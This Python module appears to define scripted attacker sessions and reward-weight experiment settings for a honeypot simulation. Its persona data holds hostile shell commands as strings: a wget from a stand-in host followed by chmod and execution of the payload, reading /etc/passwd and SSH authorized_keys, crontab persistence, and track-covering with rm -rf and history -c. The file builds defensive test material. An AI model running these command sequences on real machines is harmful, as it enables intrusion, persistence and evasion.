"""Phase 12: scripted personas and named experiment configurations for the reward (D-112, D-124, D-127).

Each ``RewardScriptStep`` extends the Phase 11 ``ScriptStep`` with the snapshot's **cumulative**
list of non-empty commands (D-115, D-128) and a scripted ``safety_trigger`` flag. The flag is a
simulation input only: nothing derives it from features, labels, risk or thresholds, and no Safety
Guard is implemented (D-124; D-033 stays open). ``scenarios.py`` is not edited.

Everything is synthetic and benign: hosts use the reserved ``example.invalid`` domain, nothing is
executed, and each step's ``full_session`` equals Phase 7 ``build_full_session(commands)`` (a test
checks this, and that the five redeclared Phase 11 personas match the originals exactly).
The scripts are open-loop: a persona's next step never depends on the agent's action (condition 5).

The configurations in ``EXPERIMENTS`` are D-127's. Every value is provisional (condition 1).
"""
from __future__ import annotations

from dataclasses import dataclass
from typing import Optional, Sequence, Tuple

from ai_core.sessions.fullsession import build_full_session

from .intent_reward import DEFAULT_CONFIG, RewardConfig
from .scenarios import FAILED, RULE_UNCERTAIN, Scenario, ScriptedClassification, ScriptStep, model, rule


@dataclass(frozen=True)
class RewardScriptStep(ScriptStep):
    commands: Optional[Tuple[str, ...]] = None    # cumulative non-empty commands at this snapshot
    safety_trigger: bool = False                  # scripted simulation input only (D-124)


def _steps(spec: Sequence[Tuple[float, Sequence[str], Optional[ScriptedClassification]]],
           trigger_at: Optional[int] = None) -> Tuple[RewardScriptStep, ...]:
    """Build steps from (elapsed_s, commands added at this snapshot, classification)."""
    out, cumulative = [], ()
    for i, (elapsed, added, cls) in enumerate(spec):
        cumulative = cumulative + tuple(added)
        out.append(RewardScriptStep(elapsed_s=elapsed, command_count=len(cumulative),
                                    full_session=build_full_session(cumulative), classification=cls, test_reward=0.0,
                                    commands=cumulative, safety_trigger=(i == trigger_at)))
    return tuple(out)


# The five Phase 11 personas, redeclared with command lists. Texts, counts, times and classifications
# equal the Phase 11 originals (tests/integration/test_phase12_reward_sim.py checks it).
BOT_RECON_BURST = Scenario("bot_recon_burst", "Automated reconnaissance burst; model results; no risky behaviour", _steps((
    (2.0, ("uname -a", "whoami"), model(Discovery=0.62, Harmless=0.91)),
    (4.0, ("cat /proc/cpuinfo", "nproc"), model(Discovery=0.88, Harmless=0.74)),
    (6.0, ("free -m", "lscpu"), model(Discovery=0.96, Harmless=0.55)),
    (8.0, ("exit",), model(Discovery=0.97, Harmless=0.52)),
)))

BOT_DROPPER = Scenario("bot_dropper", "Automated download-and-run attempt; execution and evasion labels", _steps((
    (1.5, ("cd /tmp", "uname -a"), model(Discovery=0.70, Harmless=0.60)),
    (3.0, ("wget http://example.invalid/payload.sh", "chmod +x payload.sh"), model(Execution=0.81, Discovery=0.77)),
    (4.0, ("./payload.sh", "rm -rf payload.sh"), model(Execution=0.93, Defense_Evasion=0.71, Discovery=0.80)),
    (5.0, ("exit",), model(Execution=0.93, Defense_Evasion=0.71, Discovery=0.80)),
)))

INTERACTIVE_PERSISTENCE = Scenario(
    "interactive_persistence", "Slow interactive session reaching persistence; Harmless-only start", _steps((
        (20.0, ("whoami",), model(Harmless=0.97)),
        (75.0, ("ls -la", "cat /etc/passwd"), model(Discovery=0.83, Harmless=0.80)),
        (140.0, ("crontab -l", "crontab -e"), model(Persistence=0.78, Discovery=0.85)),
        (210.0, ("cat ~/.ssh/authorized_keys", "passwd"), model(Persistence=0.90, Discovery=0.86, Harmless=0.51)),
        (260.0, ("exit",), model(Persistence=0.90, Discovery=0.86, Harmless=0.51)),
    )))

CLASSIFIER_OUTAGE = Scenario("classifier_outage", "Rule fallback, no rule match, failure and no classification", _steps((
    (3.0, ("uname -a", "id"), None),
    (6.0, ("cat /proc/cpuinfo", "wget http://example.invalid/x.sh"), rule("Discovery", "Execution")),
    (9.0, ("ls",), RULE_UNCERTAIN),
    (12.0, ("id",), FAILED),
    (15.0, ("exit",), rule("Discovery")),
)))

# "!!" is a non-empty input (counted, D-059) that cleaning reduces to nothing, which keeps the Phase 11
# count of 5 commands for the unchanged text of step 3.
IMPACT_ATTEMPT = Scenario("impact_attempt", "Other, then Impact labels with a confident Harmless co-label", _steps((
    (2.0, ("echo hello",), model(Other=0.66, Harmless=0.70)),
    (5.0, ("nproc", "top"), model(Discovery=0.60, Impact=0.72, Harmless=0.55)),
    (8.0, ("pkill -f miner", "!!"), model(Impact=0.88, Discovery=0.62)),
    (9.0, ("exit",), model(Impact=0.88, Discovery=0.62)),
)))

# Phase 12 personas.
REPEAT_FARMER = Scenario(
    "repeat_farmer", "Bot repeating the same two commands for 395 s: repeated no-value activity and the dwell cap",
    _steps(tuple((5.0 + 30.0 * k, ("uname -a", "id"), model(Discovery=0.74, Harmless=0.81)) for k in range(13))
           + ((395.0, ("exit",), model(Discovery=0.74, Harmless=0.81)),)))

LONG_DWELL = Scenario("long_dwell", "Slow interactive session lasting 900 s with few commands; unclassified start", _steps((
    (30.0, ("w",), None),
    (150.0, ("uptime",), model(Discovery=0.66, Harmless=0.90)),
    (290.0, ("ls -la",), model(Discovery=0.82, Harmless=0.70)),
    (310.0, ("df -h",), model(Discovery=0.82, Harmless=0.70)),
    (600.0, ("cat /etc/os-release",), model(Discovery=0.85, Harmless=0.60)),
    (900.0, ("exit",), model(Discovery=0.85, Harmless=0.60)),
)))

RISKY_SAFETY_TRIGGER = Scenario(
    "risky_safety_trigger", "Download, execute and persistence attempts; a scripted safety trigger ends the episode",
    _steps((
        (2.0, ("cd /tmp", "uname -a"), model(Discovery=0.70, Harmless=0.60)),
        (4.0, ("wget http://example.invalid/bot.sh",), model(Execution=0.78, Discovery=0.70)),
        (6.0, ("chmod +x bot.sh", "./bot.sh"), model(Execution=0.92, Discovery=0.72)),
        (8.0, ("crontab -e", "history -c"), model(Execution=0.90, Persistence=0.81, Defense_Evasion=0.77)),
        (9.0, ("exit",), model(Execution=0.90, Persistence=0.81, Defense_Evasion=0.77)),
    ), trigger_at=3))

PHASE11_PERSONAS: Tuple[Scenario, ...] = (BOT_RECON_BURST, BOT_DROPPER, INTERACTIVE_PERSISTENCE, CLASSIFIER_OUTAGE,
                                          IMPACT_ATTEMPT)
REWARD_SCENARIOS: Tuple[Scenario, ...] = PHASE11_PERSONAS + (REPEAT_FARMER, LONG_DWELL, RISKY_SAFETY_TRIGGER)


# ---- D-127 experiment configurations ---------------------------------------------------------------

@dataclass(frozen=True)
class Experiment:
    name: str
    description: str
    config: RewardConfig
    reject_rate: float = 0.0
    fail_rate: float = 0.0


def _cfg(name: str, **weights) -> RewardConfig:
    return RewardConfig(name=name, **weights)


_ALL_ZERO_BUT_ENGAGEMENT = dict(w_engagement=1.0, w_command_activity=0.0, w_intent=0.0, w_alignment=0.0, w_ioc=0.0,
                                w_risk=0.0, w_overhead=0.0)
_UNIFORM = dict(w_engagement=1.0, w_command_activity=1.0, w_intent=1.0, w_alignment=1.0, w_ioc=1.0, w_risk=1.0,
                w_overhead=1.0)

EXPERIMENTS: Tuple[Experiment, ...] = (
    Experiment("C0", "Baseline: the specification's proposal weights", DEFAULT_CONFIG),
    Experiment("C1", "Intelligence-heavy: w2 = 1.6, w3 = 2.4", _cfg("C1", w_command_activity=1.6, w_intent=2.4)),
    Experiment("C2", "Safety-heavy: w6 = 4.0, w7 = 1.0", _cfg("C2", w_risk=4.0, w_overhead=1.0)),
    Experiment("C3", "No alignment: w4 = 0", _cfg("C3", w_alignment=0.0)),
    Experiment("C4", "Engagement only: w1 = 1.0, every other weight 0", _cfg("C4", **_ALL_ZERO_BUT_ENGAGEMENT)),
    Experiment("C5", "Uniform: every weight 1.0", _cfg("C5", **_UNIFORM)),
    Experiment("R1", "C0 with 5% rejected and 5% failed simulated outcomes", _cfg("R1"), reject_rate=0.05,
               fail_rate=0.05),
)
EXPERIMENT_SEEDS: Tuple[int, ...] = (20261116, 20261117, 20261118, 20261119, 20261120)
TRAINING_EPISODES = 1000
